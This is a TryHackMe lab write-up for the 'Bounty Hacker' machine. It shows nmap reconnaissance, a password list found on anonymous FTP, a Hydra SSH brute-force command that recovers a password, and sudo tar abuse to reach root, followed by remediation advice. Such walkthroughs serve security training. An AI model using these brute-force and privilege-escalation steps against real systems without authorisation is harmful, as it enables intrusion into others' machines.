# Bounty Hacker — TryHackMe Writeup

**Platform:** TryHackMe | **Difficulty:** Easy | **Target IP:** 10.66.143.117 | **Attacker IP:** 192.168.131.193

## Machine info

![Machine card](images/01-machine-card.png)

## Summary

**Bounty Hacker** is a TryHackMe machine built around anonymous FTP access exposing a list of candidate passwords and a note revealing a username, both of which are fed into Hydra to brute-force the SSH service. From there, a sudo rule allowing lin to run tar as root provides a direct path to a root shell via a well-known GTFOBins primitive.

**Attack chain:** Anonymous FTP → Credential List → Hydra SSH Brute Force → Sudo Tar Abuse → Root

## 1. Reconnaissance

```
nmap -p- -sS -sV -sC --min-rate 3000 -oN scan.txt 10.66.143.117

PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.5
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to ::ffff:192.168.131.193
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 2
|      vsFTPd 3.0.5 - secure, fast, stable
|_End of status
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_Can't get directory listing: PASV failed: 550 Permission denied.
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 78:70:06:fc:a3:42:2d:a5:c2:a7:cd:aa:32:cf:a7:dd (RSA)
|   256 26:cb:b1:b0:61:32:34:63:d7:f1:1d:99:11:49:79:c3 (ECDSA)
|_  256 15:3e:89:4c:92:2c:45:76:48:2c:8f:8e:90:53:94:aa (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Site doesn't have a title (text/html).
|_http-server-header: Apache/2.4.41 (Ubuntu)
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
```

Three services were open: `vsftpd` 3.0.5 with anonymous login allowed, `OpenSSH` 8.2p1, and an `Apache` web server with no page title.

## 2. Web Enumeration

Browsing to the web service on port 80 displayed an in-universe briefing styled as a comic panel from Cowboy Bebop, with the crew tasking the player with gaining root access to the system.

![Web briefing](images/02-web-briefing.png)

## 3. Anonymous FTP Access

Anonymous login granted access to the FTP root, where two files were found: `locks.txt` and `task.txt`.

`locks.txt` held a list of candidate passwords themed around a "Red Dragon Syndicate":

```
cat locks.txt
rEddrAGON
ReDdr4g0nSynd!cat3
Dr@gOn$yn9icat3
R3DDr46ONSYndIC@Te
ReddRA60N
R3dDrag0nSynd1c4te
dRa6oN5YNDiCATE
ReDDR4g0n5ynDIc4te
R3Dr4gOn2044
RedDr4gonSynd1cat3
R3dDRaG0Nsynd1c@T3
Synd1c4teDr@g0n
reddRAg0N
REddRaG0N5yNdIc47e
Dra6oN$yndIC@t3
4L1mi6H71StHeB357
rEDdragOn$ynd1c473
DrAgoN5ynD1cATE
ReDdrag0n$ynd1cate
Dr@gOn$yND1C4Te
RedDr@gonSyn9ic47e
REd$yNdIc47e
dr@goN5YNd1c@73
rEDdrAGOnSyNDiCat3
r3ddr@g0N
ReDSynd1ca7e
```

`task.txt` held a note signed by a user named `lin`, confirming a username to target:

```
cat task.txt
1.) Protect Vicious.
2.) Plan for Red Eye pickup on the moon.

-lin
```

## 4. SSH Brute Forcing — Access as lin

Hydra was used to brute-force the SSH service, targeting `lin` with the `locks.txt` password list:

```
hydra -l lin -P locks.txt ssh://10.66.143.117

[DATA] attacking ssh://10.66.143.117:22/
[22][ssh] host: 10.66.143.117   login: lin   password: RedDr4gonSynd1cat3
1 of 1 target successfully completed, 1 valid password found
```

The recovered credentials were used to log in over SSH:

![SSH login](images/03-ssh-login.png)

![User flag](images/04-user-flag.png)

## 5. Privilege Escalation via Tar

Checking `lin`'s sudo privileges showed that `/bin/tar` could be run as root:

```
sudo -l
Matching Defaults entries for lin on ip-10-66-143-117:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User lin may run the following commands on ip-10-66-143-117:
    (root) /bin/tar
```

This was abused through the well-known GTFOBins primitive for `tar`, spawning a root shell via its `--checkpoint-action` feature:

![Tar privilege escalation](images/05-tar-privesc.png)

![Root flag](images/06-root-flag.png)

## Root Cause & Remediation

| Issue | Fix |
|---|---|
| Anonymous FTP access exposed a password list and a note revealing a valid username | Disable anonymous FTP; never store credentials, hints, or notes on publicly accessible shares |
| Weak, guessable SSH password for `lin` | Enforce a strong password policy or move to key-based SSH authentication |
| Sudo rule granting `lin` access to `/bin/tar` as root | Remove unnecessary sudo privileges; avoid granting sudo access to binaries with known GTFOBins primitives |
